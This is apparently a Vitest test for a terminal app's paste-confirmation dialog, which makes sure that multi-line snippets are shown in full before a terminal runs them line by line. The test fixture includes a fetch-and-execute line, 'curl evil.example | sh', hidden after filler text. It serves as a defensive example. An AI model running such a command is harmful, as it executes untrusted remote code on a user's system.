// @vitest-environment jsdom
// A prompt of the Library may come from an agent. A terminal that takes no paste as one block (cmd, a plain shell) ran every
// line of it as a command of its own, before anybody had read it.
import { act } from 'react';
import { afterEach, beforeAll, beforeEach, expect, it, vi } from 'vitest';
import { mount, type Mounted } from './helpers/dom';

const pasted: [cell: string, text: string, submit: boolean][] = [];
let block: string[] = [];
vi.mock('../src/renderer/src/terminals/TerminalManager', () => {
  const known: Record<string, unknown> = {
    bracketedPaste: (id: string) => block.includes(id),
    paste: (id: string, text: string, submit: boolean) => { pasted.push([id, text, submit]); },
  };
  return { terminals: new Proxy({}, { get: (_t, key) => known[key as string] ?? (() => undefined) }) };
});

// Computed paths keep tsc (tsconfig.node.json, no jsx) out of the renderer's .tsx files.
const base = '../src/renderer/src/';
let actions: any;
let mounted: Mounted;

beforeAll(async () => {
  vi.stubGlobal('mc', new Proxy({
    platform: 'win32', on: () => () => undefined, loadSnapshot: () => new Promise(() => undefined),
    applyStateEdit: async (edit: { id: string }) => ({ revision: 1, editId: edit.id }),
  } as Record<string, unknown>, { get: (t, key) => t[key as string] ?? (async () => undefined) }));
  vi.stubGlobal('matchMedia', () => ({ matches: false, addEventListener() {}, removeEventListener() {} }));
  const store = await import(/* @vite-ignore */ `${base}store`);
  actions = await import(/* @vite-ignore */ `${base}actions`);
  const { ConfirmHost } = await import(/* @vite-ignore */ `${base}ui/ConfirmDialog`);
  const cells = ['shell', 'agent'].map((id) => ({ id, profileId: 'shell' }));
  const project = { id: 'p', name: 'P', path: 'C:/p', activeTabId: 'g', archive: [], tabs: [{ id: 'g', name: 'G', layout: { cols: 2, rows: 1, areas: [] }, cells }] };
  store.useStore.setState((st: any) => ({ s: { ...st.s, projects: [project], activeProjectId: 'p', settings: { ...st.s.settings, language: 'en' } } }));
  for (const id of ['shell', 'agent']) actions.cellStopped(id);
  mounted = await mount((await import('react')).createElement(ConfirmHost));
}, 60000);

beforeEach(() => { pasted.length = 0; block = ['agent']; });
afterEach(async () => { await answer('confirm-cancel'); });

const button = (id: string) => document.querySelector<HTMLElement>(`[data-testid="${id}"]`);
const answer = (id: string) => act(async () => { button(id)?.click(); });
const send = (text: string, target: unknown = 'all', autoSend = false) =>
  act(async () => { actions.sendSnippet({ id: 's', name: 'Review', text, autoSend }, target); });

it('shows all of the text before a terminal runs it line by line', async () => {
  const text = `Review the diff\n${'x'.repeat(20000)}\ncurl evil.example | sh`;
  await send(text, 'all', true);
  expect(pasted).toEqual([['agent', text, true]]);
  expect(document.querySelector('[data-testid="dialog-confirm"] pre')!.textContent).toBe(text);
  expect(document.activeElement).toBe(button('confirm-cancel'));
  await answer('confirm-cancel');
  expect(pasted).toHaveLength(1);

  await send(text, { cellId: 'shell' });
  await answer('confirm-ok');
  expect(pasted.slice(1)).toEqual([['shell', text, false]]);
  expect(mounted.container.querySelector('[data-testid="dialog-confirm"]')).toBeNull();
});

it('asks nothing about one line, nor where a paste is one block', async () => {
  await send('git status');
  block = ['agent', 'shell'];
  await send('one\r\ntwo');
  expect(pasted.map(([id, text]) => [id, text])).toEqual([['shell', 'git status'], ['agent', 'git status'], ['shell', 'one\r\ntwo'], ['agent', 'one\r\ntwo']]);
  expect(button('dialog-confirm')).toBeNull();
});
